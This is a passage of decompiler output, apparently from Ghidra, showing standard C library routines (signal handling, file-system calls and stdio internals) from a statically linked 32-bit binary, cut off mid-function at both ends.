    local_14 = PTR___restore_rt_000907d8;
    if ((param_2[0x21] & 8) == 0) {
      local_14 = PTR___restore_000907dc;
    }
    memcpy(auStack_24,param_2 + 1,0x10);
  }
  syscall(0);
  __syscall_ret(0xffffef9e);
  return;
}

// ---- sigaction @ 00049db0 ----

int sigaction(int __sig,sigaction *__act,sigaction *__oact)

{
  int *piVar1;
  int iVar2;
  undefined1 auStack_20 [20];
  
  if ((__sig - 0x20U < 3) || (0x7e < __sig - 1U)) {
    iVar2 = -1;
    piVar1 = __errno_location();
    *piVar1 = 0x16;
  }
  else {
    if (__sig == 6) {
      __block_all_sigs(auStack_20);
      __lock(PTR___abort_lock_000907e4);
    }
    iVar2 = __libc_sigaction(__sig,__act,__oact);
    if (__sig == 6) {
      __unlock(PTR___abort_lock_000907e4);
      __restore_sigs(auStack_20);
    }
  }
  return iVar2;
}

// ---- sigaddset @ 00049ebc ----

int sigaddset(sigset_t *__set,int __signo)

{
  uint uVar1;
  int *piVar2;
  
  uVar1 = __signo - 1;
  if ((uVar1 < 0x7f) && (2 < __signo - 0x20U)) {
    __set->__val[uVar1 >> 5] = __set->__val[uVar1 >> 5] | 1 << (uVar1 & 0x1f);
    return 0;
  }
  piVar2 = __errno_location();
  *piVar2 = 0x16;
  return -1;
}

// ---- sigemptyset @ 00049f3c ----

int sigemptyset(sigset_t *__set)

{
  __set->__val[0] = 0;
  __set->__val[1] = 0;
  __set->__val[2] = 0;
  __set->__val[3] = 0;
  return 0;
}

// ---- signal @ 00049f54 ----

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
  int iVar1;
  _union_1051 _Var2;
  _union_1051 local_128;
  undefined1 auStack_124 [128];
  undefined4 local_a4;
  _union_1051 local_9c [36];
  
  memset(auStack_124,0,0x88);
  local_a4 = 0x10000000;
  local_128.sa_handler = __handler;
  iVar1 = sigaction(__sig,(sigaction *)&local_128,(sigaction *)local_9c);
  _Var2 = (_union_1051)0xffffffff;
  if (-1 < iVar1) {
    _Var2 = local_9c[0];
  }
  return _Var2.sa_handler;
}

// ---- sigprocmask @ 00049fd8 ----

int sigprocmask(int __how,sigset_t *__set,sigset_t *__oset)

{
  int iVar1;
  int *piVar2;
  
  iVar1 = pthread_sigmask(__how,__set,__oset);
  if (iVar1 != 0) {
    piVar2 = __errno_location();
    *piVar2 = iVar1;
    iVar1 = -1;
  }
  return iVar1;
}

// ---- chmod @ 0004a038 ----

int chmod(char *__file,__mode_t __mode)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfaf;
  }
  else {
    uVar2 = 0xfffff051;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- __syscall2 @ 0004a078 ----

int __syscall2(int param_1)

{
  syscall(0);
  if ((param_1 != 0) && (0 < param_1)) {
    param_1 = -param_1;
  }
  return param_1;
}

// ---- __fstatat_time64 @ 0004a0a8 ----
void __fstatat_time64(void)

{
  syscall(0);
  __syscall_ret(0xffffeef2);
  return;
}

// ---- mkdir @ 0004a600 ----

int mkdir(char *__path,__mode_t __mode)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfc7;
  }
  else {
    uVar2 = 0xfffff039;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- __stat_time64 @ 0004a640 ----

void __stat_time64(undefined4 param_1,undefined4 param_2)

{
  __fstatat_time64(0xffffff9c,param_1,param_2,0);
  return;
}

// ---- statfs @ 0004a664 ----

int statfs(char *__file,statfs *__buf)

{
  void *pvVar1;
  int iVar2;
  undefined4 uVar3;
  int in_a3;
  
  pvVar1 = memset(__buf,0,0x60);
  syscall(0);
  if (in_a3 == 0) {
    uVar3 = 0x109f;
  }
  else {
    uVar3 = 0xffffef61;
  }
  iVar2 = __syscall_ret(uVar3,0x60,pvVar1);
  return iVar2;
}

// ---- statvfs @ 0004a6e8 ----

int statvfs(char *__file,statvfs64 *__buf)

{
  int iVar1;
  int iVar2;
  statfs sStack_68;
  ulong local_28;
  ulong local_24;
  
  iVar1 = statfs(__file,&sStack_68);
  iVar2 = -1;
  if (-1 < iVar1) {
    memset(__buf,0,0x60);
    __buf->f_bsize = sStack_68.f_bsize;
    if (sStack_68.f_blocks == 0) {
      sStack_68.f_blocks = sStack_68.f_bsize;
    }
    __buf->f_frsize = sStack_68.f_blocks;
    *(__fsblkcnt_t *)&__buf->f_blocks = sStack_68.f_bavail;
    *(__fsfilcnt_t *)((int)&__buf->f_blocks + 4) = sStack_68.f_files;
    *(__fsfilcnt_t *)&__buf->f_bfree = sStack_68.f_ffree;
    *(int *)&__buf->f_bavail = sStack_68.f_spare[0];
    *(int *)((int)&__buf->f_bfree + 4) = sStack_68.f_fsid.__val[0];
    *(int *)&__buf->f_files = sStack_68.f_fsid.__val[1];
    *(int *)&__buf->f_ffree = sStack_68.f_frsize;
    *(int *)&__buf->f_favail = sStack_68.f_frsize;
    *(int *)((int)&__buf->f_bavail + 4) = sStack_68.f_spare[1];
    __buf->__f_unused = sStack_68.f_spare[2];
    *(int *)((int)&__buf->f_files + 4) = sStack_68.f_namelen;
    __buf->f_flag = local_24;
    *(int *)((int)&__buf->f_ffree + 4) = sStack_68.f_flags;
    *(int *)((int)&__buf->f_favail + 4) = sStack_68.f_flags;
    __buf->f_namemax = local_28;
    iVar2 = 0;
  }
  return iVar2;
}

// ---- umask @ 0004a7dc ----

__mode_t umask(__mode_t __mask)

{
  __mode_t _Var1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfdc;
  }
  else {
    uVar2 = 0xfffff024;
  }
  _Var1 = __syscall_ret(uVar2);
  return _Var1;
}

// ---- __utimensat_time64 @ 0004a81c ----
void __utimensat_time64(int param_1,int *param_2,int *param_3,int param_4)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  int local_40;
  uint local_3c;
  int local_38;
  int local_34;
  int local_30;
  uint local_2c;
  int local_28;
  int local_24;
  uint local_20;
  int local_1c;
  uint local_18;
  int local_14;
  
  if (param_3 == (int *)0x0) {
LAB_0004a960:
    iVar3 = 0;
    iVar1 = 0;
    iVar7 = 0;
    uVar5 = 0;
    iVar6 = 0;
    uVar4 = 0;
  }
  else {
    iVar1 = param_3[3];
    iVar3 = param_3[7];
    if (iVar1 == 0x3fffffff) {
      if (iVar3 == 0x3fffffff) {
        param_3 = (int *)0x0;
        goto LAB_0004a960;
      }
LAB_0004a870:
      iVar6 = 0;
      uVar4 = 0;
    }
    else {
      if (iVar1 + 0xc0000002U < 2) goto LAB_0004a870;
      iVar6 = *param_3;
      uVar4 = param_3[1];
    }
    iVar7 = 0;
    if (iVar3 + 0xc0000002U < 2) {
      uVar5 = 0;
    }
    else {
      iVar7 = param_3[4];
      uVar5 = param_3[5];
    }
  }
  if ((uint)(uVar4 + 0x80000000 < uVar4) + iVar6 != 0 ||
      (uint)(uVar5 + 0x80000000 < uVar5) + iVar7 != 0) {
    piVar2 = (int *)0x0;
    if (param_3 != (int *)0x0) {
      local_38 = iVar1 >> 0x1f;
      local_28 = iVar3 >> 0x1f;
      piVar2 = &local_40;
      local_40 = iVar6;
      local_3c = uVar4;
      local_34 = iVar1;
      local_30 = iVar7;
      local_2c = uVar5;
      local_24 = iVar3;
    }
    syscall(0);
    iVar1 = 0x113c;
    if (param_4 != 0) {
      iVar1 = -0x113c;
    }
    if (iVar1 == -0x59) {
      iVar1 = -0x7a;
    }
    __syscall_ret(iVar1,param_2,piVar2);
    return;
  }
  if (param_3 != (int *)0x0) {
    local_20 = uVar4;
    local_1c = iVar1;
    local_18 = uVar5;
    local_14 = iVar3;
  }
  syscall(0);
  iVar1 = 0x10dc;
  if (param_4 != 0) {
    iVar1 = -0x10dc;
  }
  if ((iVar1 != -0x59) || (param_4 != 0)) goto LAB_0004aac8;
  uVar4 = 0;
  if (param_3 == (int *)0x0) {
LAB_0004aa50:
    syscall(0);
    iVar1 = 0x10c4;
    if (uVar4 != 0) {
      iVar1 = -0x10c4;
    }
    if ((iVar1 == -0x59) && (param_1 == -100)) {
      syscall(0);
      param_2 = param_3;
      if (uVar4 == 0) {
        iVar1 = 0x10ab;
      }
      else {
        iVar1 = -0x10ab;
      }
    }
  }
  else {
    uVar4 = param_3[3];
    if (uVar4 < 1000000000) {
      local_3c = (int)uVar4 / 1000;
      local_40 = param_3[1];
      uVar4 = param_3[7];
      if (uVar4 < 1000000000) {
        local_34 = (int)uVar4 / 1000;
        local_38 = param_3[5];
        param_3 = &local_40;
        goto LAB_0004aa50;
      }
    }
    iVar1 = -0x59;
    if (1 < uVar4 + 0xc0000002) {
      iVar1 = -0x16;
    }
  }
LAB_0004aac8:
  __syscall_ret(iVar1,param_2);
  return;
}

// ---- __fclose_ca @ 0004aaf4 ----

void __fclose_ca(int param_1)

{
  (**(code **)(param_1 + 0xc))();
  return;
}

// ---- __fopen_rb_ca @ 0004ab04 ----

undefined4 * __fopen_rb_ca(undefined4 param_1,undefined4 *param_2,int param_3,int param_4)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  
  iVar2 = param_4;
  memset(param_2,0,0x90);
  syscall(0);
  uVar3 = 0xfa5;
  if (iVar2 != 0) {
    uVar3 = 0xfffff05b;
  }
  iVar2 = __syscall_ret(uVar3,0x82000);
  param_2[0xf] = iVar2;
  if (iVar2 < 0) {
    param_2 = (undefined4 *)0x0;
  }
  else {
    syscall(0);
    *param_2 = 9;
    param_2[8] = PTR___stdio_read_000907f8;
    param_2[10] = PTR___stdio_seek_000907fc;
    puVar1 = PTR___stdio_close_00090800;
    param_2[0xb] = param_3 + 8;
    param_2[3] = puVar1;
    param_2[0xc] = param_4 + -8;
    param_2[0x13] = 0xffffffff;
  }
  return param_2;
}

// ---- dummy @ 0004ac0c ----

undefined4 dummy(undefined4 param_1)

{
  return param_1;
}

// ---- __stdio_close @ 0004ac14 ----

void __stdio_close(int param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  undefined4 uVar1;
  
  dummy(*(undefined4 *)(param_1 + 0x3c));
  syscall(0);
  if (param_4 == 0) {
    uVar1 = 0xfa6;
  }
  else {
    uVar1 = 0xfffff05a;
  }
  __syscall_ret(uVar1);
  return;
}

// ---- __stdio_read @ 0004ac7c ----

uint __stdio_read(uint *param_1,int param_2,uint param_3,int param_4)

{
  int iVar1;
  uint uVar2;
  undefined1 *puVar3;
  uint uVar4;
  int *piVar5;
  int local_28;
  uint local_24;
  int *local_20;
  uint local_1c;
  
  local_1c = param_1[0xc];
  local_20 = (int *)param_1[0xb];
  local_24 = param_3 - (local_1c != 0);
  if (local_24 == 0) {
    iVar1 = 0xfa3;
    syscall(0);
    piVar5 = local_20;
    uVar2 = local_1c;
  }
  else {
    iVar1 = 0x1031;
    syscall(0);
    piVar5 = &local_28;
    uVar2 = 2;
  }
  if ((param_4 != 0) && (iVar1 != 0)) {
    iVar1 = -iVar1;
  }
  local_28 = param_2;
  uVar2 = __syscall_ret(iVar1,piVar5,uVar2);
  if ((int)uVar2 < 1) {
    uVar4 = 0x20;
    if (uVar2 == 0) {
      uVar4 = 0x10;
    }
    *param_1 = *param_1 | uVar4;
    uVar2 = 0;
  }
  else if (local_24 < uVar2) {
    puVar3 = (undefined1 *)param_1[0xb];
    param_1[2] = (uint)(puVar3 + (uVar2 - local_24));
    param_1[1] = (uint)puVar3;
    uVar2 = param_3;
    if (param_1[0xc] != 0) {
      param_1[1] = (uint)(puVar3 + 1);
      *(undefined1 *)(param_2 + param_3 + -1) = *puVar3;
    }
  }
  return uVar2;
}

// ---- __stdio_seek @ 0004adb4 ----

__off64_t __stdio_seek(int param_1,int param_2,undefined4 param_3,undefined4 param_4,
                      __off64_t param_5)

{
  __off64_t _Var1;
  
  _Var1 = lseek64(*(int *)(param_1 + 0x3c),param_5,param_2);
  return _Var1;
}

// ---- dummy @ 0004add4 ----

void dummy(void)

{
  return;
}

// ---- fclose @ 0004addc ----

int fclose(FILE *__stream)

{
  uint uVar1;
  uint uVar2;
  int *piVar3;
  _IO_FILE *p_Var4;
  int iVar5;
  
  iVar5 = 0;
  if (-1 < *(int *)&__stream->field_0x4c) {
    iVar5 = __lockfile();
  }
  uVar1 = fflush_unlocked(__stream);
  uVar2 = (*(code *)__stream->_IO_read_base)(__stream);
  if (iVar5 != 0) {
    __unlockfile(__stream);
  }
  if ((__stream->_flags & 1U) == 0) {
    dummy(__stream);
    piVar3 = (int *)__ofl_lock();
    p_Var4 = __stream->_chain;
    if (p_Var4 != (_IO_FILE *)0x0) {
      p_Var4->_fileno = __stream->_fileno;
    }
    iVar5 = __stream->_fileno;
    if (iVar5 != 0) {
      *(_IO_FILE **)(iVar5 + 0x34) = p_Var4;
    }
    if ((FILE *)*piVar3 == __stream) {
      *piVar3 = iVar5;
    }
    __ofl_unlock();
    free(__stream->__pad3);
    free(__stream);
  }
  return uVar1 | uVar2;
}

// ---- fflush_unlocked @ 0004af44 ----

int fflush_unlocked(FILE *__stream)

{
  uint uVar1;
  undefined4 *puVar2;
  FILE *__stream_00;
  uint uVar3;
  int iVar4;
  
  if (__stream == (FILE *)0x0) {
    uVar3 = 0;
    if (*(int *)PTR_dummy_00090820 != 0) {
      uVar3 = fflush_unlocked(*(FILE **)PTR_dummy_00090820);
    }
    if (*(int *)PTR___stderr_used_00090824 != 0) {
      uVar1 = fflush_unlocked(*(FILE **)PTR___stderr_used_00090824);
      uVar3 = uVar3 | uVar1;
    }
    puVar2 = (undefined4 *)__ofl_lock();
    for (__stream_00 = (FILE *)*puVar2; __stream_00 != (FILE *)0x0;
        __stream_00 = (FILE *)__stream_00->_fileno) {
      iVar4 = 0;
      if (-1 < *(int *)&__stream_00->field_0x4c) {
        iVar4 = __lockfile(__stream_00);
      }
      if (__stream_00->_IO_write_ptr != __stream_00->_IO_buf_base) {
        uVar1 = fflush_unlocked(__stream_00);
        uVar3 = uVar3 | uVar1;
      }
      if (iVar4 != 0) {
        __unlockfile(__stream_00);
      }
    }
    __ofl_unlock();
  }
  else {
    uVar3 = 0;
    if (-1 < *(int *)&__stream->field_0x4c) {
      uVar3 = __lockfile();
    }
    if ((__stream->_IO_write_ptr == __stream->_IO_buf_base) ||
       ((*(code *)__stream->_IO_save_base)(__stream,0,0), __stream->_IO_write_ptr != (char *)0x0)) {
      if (__stream->_IO_read_ptr != __stream->_IO_read_end) {
        (*(code *)__stream->_IO_backup_base)(__stream);
      }
      __stream->_IO_write_base = (char *)0x0;
      __stream->_IO_buf_base = (char *)0x0;
      __stream->_IO_write_ptr = (char *)0x0;
      __stream->_IO_read_end = (char *)0x0;
      __stream->_IO_read_ptr = (char *)0x0;
      if (uVar3 != 0) {
        __unlockfile(__stream);
        uVar3 = 0;
      }
    }
    else {
      if (uVar3 != 0) {
        __unlockfile(__stream);
      }
      uVar3 = 0xffffffff;
    }
  }
  return uVar3;
}

// ---- fgets_unlocked @ 0004b180 ----

char * fgets_unlocked(char *__s,int __n,FILE *__stream)

{
  void *pvVar1;
  byte *pbVar2;
  uint uVar3;
  char *pcVar4;
  char *__dest;
  uint uVar5;
  int iVar6;
  uint __n_00;
  
  iVar6 = 0;
  if (-1 < *(int *)&__stream->field_0x4c) {
    iVar6 = __lockfile(__stream);
  }
  uVar5 = __n - 1;
  __dest = __s;
  if (__n < 2) {
    __stream->_lock = (_IO_lock_t *)((int)__stream->_lock - 1U | (uint)__stream->_lock);
    if (iVar6 != 0) {
      __unlockfile(__stream);
    }
    if (uVar5 == 0) {
      *__s = '\0';
    }
    else {
      __s = (char *)0x0;
    }
  }
  else {
    do {
      if (uVar5 == 0) break;
      pcVar4 = __stream->_IO_read_ptr;
      if (pcVar4 != __stream->_IO_read_end) {
        pvVar1 = memchr(pcVar4,10,(int)__stream->_IO_read_end - (int)pcVar4);
        pcVar4 = __stream->_IO_read_ptr;
        if (pvVar1 == (void *)0x0) {
          uVar3 = (int)__stream->_IO_read_end - (int)pcVar4;
        }
        else {
          uVar3 = (int)pvVar1 + (1 - (int)pcVar4);
        }
        __n_00 = uVar5;
        if (uVar3 < uVar5) {
          __n_00 = uVar3;
        }
        memcpy(__dest,pcVar4,__n_00);
        __stream->_IO_read_ptr = __stream->_IO_read_ptr + __n_00;
        __dest = __dest + __n_00;
        uVar5 = uVar5 - __n_00;
        if ((pvVar1 != (void *)0x0) || (uVar5 == 0)) break;
      }
      pbVar2 = (byte *)__stream->_IO_read_ptr;
      if (pbVar2 == (byte *)__stream->_IO_read_end) {
        uVar3 = __uflow(__stream);
        if ((int)uVar3 < 0) {
          if ((__dest == __s) || ((__stream->_flags & 0x10U) == 0)) {
            __s = (char *)0x0;
            goto LAB_0004b37c;
          }
          break;
        }
      }
      else {
        __stream->_IO_read_ptr = (char *)(pbVar2 + 1);
        uVar3 = (uint)*pbVar2;
      }
      pcVar4 = __dest + 1;
      *__dest = (char)uVar3;
      uVar5 = uVar5 - 1;
      __dest = pcVar4;
    } while ((char)uVar3 != '\n');
    if (__s != (char *)0x0) {
      *__dest = '\0';
    }
LAB_0004b37c:
    if (iVar6 != 0) {
      __unlockfile(__stream);
    }
  }
  return __s;
}

// ---- fopen64 @ 0004b3ac ----

FILE * fopen64(char *__filename,char *__modes)

{
  char *pcVar1;
  int *piVar2;
  uint uVar3;
  int __fd;
  undefined4 uVar4;
  int in_a3;
  FILE *pFVar5;
  
  pcVar1 = strchr(PTR_DAT_0008ffd0 + -0x2f90,(int)*__modes);
  if (pcVar1 == (char *)0x0) {
    piVar2 = __errno_location();
    *piVar2 = 0x16;
    pFVar5 = (FILE *)0x0;
  }
  else {
    uVar3 = __fmodeflags(__modes);
    syscall(0);
    if (in_a3 == 0) {
      uVar4 = 0xfa5;
    }
    else {
      uVar4 = 0xfffff05b;
    }
    pFVar5 = (FILE *)0x0;
    __fd = __syscall_ret(uVar4,uVar3 | 0x2000,0x1b6);
    if (-1 < __fd) {
      if ((uVar3 & 0x80000) != 0) {
        syscall(0);
      }
      pFVar5 = fdopen(__fd,__modes);
      if (pFVar5 == (FILE *)0x0) {
        syscall(0);
      }
    }
  }
  return pFVar5;
}

// ---- fprintf @ 0004b4e0 ----

int fprintf(FILE *__stream,char *__format,...)

{
  int iVar1;
  undefined4 in_a2;
  undefined4 in_a3;
  undefined4 local_res8;
  undefined4 local_resc;
  
  local_res8 = in_a2;
  local_resc = in_a3;
  iVar1 = vfprintf(__stream,__format,&local_res8);
  return iVar1;
}

// ---- locking_putc @ 0004b524 ----

uint locking_putc(byte param_1,_IO_FILE *param_2,undefined4 param_3,int param_4)

{
  byte *pbVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  undefined1 *puVar5;
  
  puVar5 = &param_2->field_0x4c;
  SYNC(0);
  iVar3 = *(int *)puVar5;
  if (iVar3 == 0) {
    *(undefined4 *)puVar5 = 0x3fffffff;
  }
  SYNC(0);
  if (iVar3 != 0) {
    __lockfile(param_2);
  }
  uVar4 = (uint)param_1;
  if (*(uint *)&param_2->_offset != uVar4) {
    pbVar1 = (byte *)param_2->_IO_write_ptr;
    if (pbVar1 != (byte *)param_2->_IO_write_base) {
      param_2->_IO_write_ptr = (char *)(pbVar1 + 1);
      *pbVar1 = param_1;
      goto LAB_0004b5cc;
    }
  }
  uVar4 = __overflow(param_2,uVar4);
LAB_0004b5cc:
  SYNC(0);
  uVar2 = *(uint *)puVar5;
  *(undefined4 *)puVar5 = 0;
  SYNC(0);
  if ((uVar2 & 0x40000000) != 0) {
    syscall(0);
    iVar3 = 0x108e;
    if (param_4 != 0) {
      iVar3 = -0x108e;
    }
    if (iVar3 == -0x59) {
      syscall(0);
    }
  }
  return uVar4;
}

// ---- fputc @ 0004b674 ----

int fputc(int __c,FILE *__stream)

{
  uint uVar1;
  int iVar2;
  char *pcVar3;
  undefined4 in_HW_ULR;
  
  uVar1 = *(uint *)&__stream->field_0x4c;
  if ((-1 < (int)uVar1) &&
     ((uVar1 == 0 ||
      (iVar2 = getHWRegister(in_HW_ULR), (uVar1 & 0xbfffffff) != *(uint *)(iVar2 + -0x7060))))) {
    iVar2 = locking_putc(__c,__stream);
    return iVar2;
  }
  uVar1 = __c & 0xff;
  if (uVar1 != *(uint *)&__stream->_offset) {
    pcVar3 = __stream->_IO_write_ptr;
    if (pcVar3 != __stream->_IO_write_base) {
      __stream->_IO_write_ptr = pcVar3 + 1;
      *pcVar3 = (char)__c;
      return uVar1;
    }
  }
  iVar2 = __overflow(__stream,uVar1);
  return iVar2;
}

// ---- fputs @ 0004b710 ----

int fputs(char *__s,FILE *__stream)

{
  size_t __n;
  size_t sVar1;
  
  __n = strlen(__s);
  sVar1 = fwrite(__s,1,__n,__stream);
  return -(uint)(sVar1 != __n);
}

// ---- fread_unlocked @ 0004b780 ----

size_t fread_unlocked(void *__ptr,size_t __size,size_t __n,FILE *__stream)

{
  int iVar1;
  char *__src;
  uint uVar2;
  size_t sVar3;
  int iVar4;
  uint uVar5;
  
  uVar5 = __size * __n;
  sVar3 = 0;
  if (__size != 0) {
    sVar3 = __n;
  }
  iVar4 = 0;
  if (-1 < *(int *)&__stream->field_0x4c) {
    iVar4 = __lockfile(__stream);
  }
  __src = __stream->_IO_read_ptr;
  __stream->_lock = (_IO_lock_t *)((int)__stream->_lock - 1U | (uint)__stream->_lock);
  uVar2 = uVar5;
  if (__src != __stream->_IO_read_end) {
    uVar2 = (int)__stream->_IO_read_end - (int)__src;
    if (uVar5 < uVar2) {
      uVar2 = uVar5;
    }
    memcpy(__ptr,__src,uVar2);
    __ptr = (void *)((int)__ptr + uVar2);
    __stream->_IO_read_ptr = __stream->_IO_read_ptr + uVar2;
    uVar2 = uVar5 - uVar2;
  }
  while( true ) {
    if (uVar2 == 0) {
      if (iVar4 != 0) {
        __unlockfile(__stream);
      }
      return sVar3;
    }
    iVar1 = __toread(__stream);
    if (iVar1 != 0) break;
    iVar1 = (*(code *)__stream->_IO_buf_end)(__stream,__ptr,uVar2);
    __ptr = (void *)((int)__ptr + iVar1);
    if (iVar1 == 0) break;
    uVar2 = uVar2 - iVar1;
  }
  if (iVar4 != 0) {
    __unlockfile(__stream);
  }
  uVar5 = (uVar5 - uVar2) / __size;
  if (__size != 0) {
    return uVar5;
  }
  trap(0x1c00);
  return uVar5;
}

// ---- __fwritex @ 0004b920 ----

uint __fwritex(void *param_1,uint param_2,int param_3)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  
  if ((*(int *)(param_3 + 0x10) == 0) && (iVar3 = __towrite(param_3), iVar3 != 0)) {
    return 0;
  }
  if ((uint)(*(int *)(param_3 + 0x10) - *(int *)(param_3 + 0x14)) < param_2) {
    uVar2 = (**(code **)(param_3 + 0x24))(param_3,param_1,param_2);
    return uVar2;
  }
  uVar2 = param_2;
  uVar1 = param_2;
  if (-1 < *(int *)(param_3 + 0x50)) {
    do {
      uVar4 = uVar1;
      if (uVar4 == 0) goto LAB_0004b9d8;
      uVar1 = uVar4 - 1;
    } while (*(char *)((int)param_1 + (uVar4 - 1)) != '\n');
    uVar2 = (**(code **)(param_3 + 0x24))(param_3,param_1,uVar4);
    param_1 = (void *)((int)param_1 + uVar4);
    if (uVar2 < uVar4) {
      return uVar2;
    }
    uVar2 = param_2 - uVar4;
  }
LAB_0004b9d8:
  memcpy(*(void **)(param_3 + 0x14),param_1,uVar2);
  *(uint *)(param_3 + 0x14) = *(int *)(param_3 + 0x14) + uVar2;
  return param_2;
}

// ---- fwrite @ 0004ba6c ----

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
  uint uVar1;
  int iVar2;
  size_t sVar3;
  
  sVar3 = 0;
  if (__size != 0) {
    sVar3 = __n;
  }
  iVar2 = 0;
  if (-1 < *(int *)&__s->field_0x4c) {
    iVar2 = __lockfile(__s);
  }
  uVar1 = __fwritex(__ptr,__size * __n,__s);
  if (iVar2 != 0) {
    __unlockfile(__s);
  }
  if ((__size * __n != uVar1) && (sVar3 = uVar1 / __size, __size == 0)) {
    trap(0x1c00);
  }
  return sVar3;
}

// ---- locking_getc @ 0004bb54 ----

uint locking_getc(_IO_FILE *param_1,undefined4 param_2,undefined4 param_3,int param_4)

{
  byte *pbVar1;
  uint uVar2;
  int iVar3;
  undefined1 *puVar4;
  uint uVar5;
  
  puVar4 = &param_1->field_0x4c;
  SYNC(0);
  iVar3 = *(int *)puVar4;
  if (iVar3 == 0) {
    *(undefined4 *)puVar4 = 0x3fffffff;
  }
  SYNC(0);
  if (iVar3 != 0) {
    __lockfile();
  }
  pbVar1 = (byte *)param_1->_IO_read_ptr;
  if (pbVar1 == (byte *)param_1->_IO_read_end) {
    uVar5 = __uflow(param_1);
  }
  else {
    param_1->_IO_read_ptr = (char *)(pbVar1 + 1);
    uVar5 = (uint)*pbVar1;
  }
  SYNC(0);
  uVar2 = *(uint *)puVar4;
  *(undefined4 *)puVar4 = 0;
  SYNC(0);
  if ((uVar2 & 0x40000000) != 0) {
    syscall(0);
    iVar3 = 0x108e;
    if (param_4 != 0) {
      iVar3 = -0x108e;
    }
    if (iVar3 == -0x59) {
      syscall(0);
    }
  }
  return uVar5;
}

// ---- getc @ 0004bc88 ----

int getc(_IO_FILE *__fp)

{
  uint uVar1;
  byte *pbVar2;
  int iVar3;
  undefined4 in_HW_ULR;
  
  uVar1 = *(uint *)&__fp->field_0x4c;
  if ((-1 < (int)uVar1) &&
     ((uVar1 == 0 ||
      (iVar3 = getHWRegister(in_HW_ULR), (uVar1 & 0xbfffffff) != *(uint *)(iVar3 + -0x7060))))) {
    iVar3 = locking_getc();
    return iVar3;
  }
  pbVar2 = (byte *)__fp->_IO_read_ptr;
  if (pbVar2 == (byte *)__fp->_IO_read_end) {
    iVar3 = __uflow(__fp);
    return iVar3;
  }
  __fp->_IO_read_ptr = (char *)(pbVar2 + 1);
  return (uint)*pbVar2;
}

// ---- __ofl_lock @ 0004bd18 ----

undefined * __ofl_lock(void)

{
  __lock(PTR_DAT_00090148 + -0x2f5c);
  return PTR_DAT_00090148 + -0x2f58;
}

// ---- __ofl_unlock @ 0004bd58 ----

void __ofl_unlock(void)

{
  __unlock(PTR_DAT_00090148 + -0x2f5c);
  return;
}

// ---- rename @ 0004bd78 ----

int rename(char *__old,char *__new)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfc6;
  }
  else {
    uVar2 = 0xfffff03a;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- snprintf @ 0004bdb8 ----

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  int iVar1;
  undefined4 in_a3;
  undefined4 local_resc;
  
  local_resc = in_a3;
  iVar1 = vsnprintf(__s,__maxlen,__format,&local_resc);
  return iVar1;
}

// ---- sscanf @ 0004bdf8 ----

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  undefined4 in_a2;
  undefined4 in_a3;
  undefined4 local_res8;
  undefined4 local_resc;
  
  local_res8 = in_a2;
  local_resc = in_a3;
  iVar1 = vsscanf(__s,__format,&local_res8);
  return iVar1;
}

// ---- pop_arg @ 0004be3c ----

void pop_arg(undefined4 param_1,int param_2)

{
  if (param_2 - 9U < 0x12) {
    (*(code *)(self_path + *(int *)(PTR_DAT_0008ffd0 + (param_2 - 9U) * 4 + -0x2f8c) + 0xbe8))();
    return;
  }
  return;
}

// ---- fmt_u @ 0004bf8c ----
char * fmt_u(undefined4 param_1,undefined4 param_2,char *param_3)

{
  int iVar1;
  uint uVar2;
  UDItype UVar3;
  UDItype UVar4;
  undefined4 uVar5;
  undefined4 in_stack_ffffffec;
  
  UVar4 = CONCAT44(param_1,param_2);
  uVar5 = 0x97e50;
  while( true ) {
    iVar1 = (int)(UVar4 >> 0x20);
    uVar2 = (uint)UVar4;
    if (iVar1 == 0) break;
    UVar3 = __umoddi3(CONCAT44(uVar5,in_stack_ffffffec),CONCAT44(uVar2,iVar1));
    param_3[-1] = (char)UVar3 + '0';
    UVar4 = __udivdi3(CONCAT44(uVar5,in_stack_ffffffec),CONCAT44((int)UVar4,(int)(UVar4 >> 0x20)));
    param_3 = param_3 + -1;
  }
  for (; uVar2 != 0; uVar2 = uVar2 / 10) {
    param_3 = param_3 + -1;
    *param_3 = (char)(uVar2 % 10) + '0';
  }
  return param_3;
}

// ---- getint @ 0004c040 ----

void getint(undefined4 *param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  
  uVar1 = 0;
  while( true ) {
    uVar3 = (int)*(char *)*param_1 - 0x30;
    if (9 < uVar3) break;
    if (uVar1 < 0xccccccd) {
      uVar2 = 0xffffffff;
      if ((int)uVar3 <= (int)(uVar1 * -10 + 0x7fffffff)) {
        uVar2 = uVar3 + uVar1 * 10;
      }
    }
    else {
      uVar2 = 0xffffffff;
    }
    *param_1 = (char *)*param_1 + 1;
    uVar1 = uVar2;
  }
  return;
}

// ---- out @ 0004c0b4 ----

void out(uint *param_1,undefined4 param_2,undefined4 param_3)

{
  if ((*param_1 & 0x20) == 0) {
    __fwritex(param_2,param_3,param_1);
    return;
  }
  return;
}

// ---- pad @ 0004c0f0 ----

void pad(undefined4 param_1,int param_2,int param_3,int param_4,uint param_5)

{
  uint uVar1;
  uint uVar2;
  undefined1 auStack_118 [256];
  
  if (((param_5 & 0x12000) == 0) && (uVar2 = param_3 - param_4, param_4 < param_3)) {
    uVar1 = uVar2;
    if (0x100 < uVar2) {
      uVar1 = 0x100;
    }
    memset(auStack_118,param_2,uVar1);
    for (uVar1 = uVar2; 0xff < (int)uVar1; uVar1 = uVar1 - 0x100) {
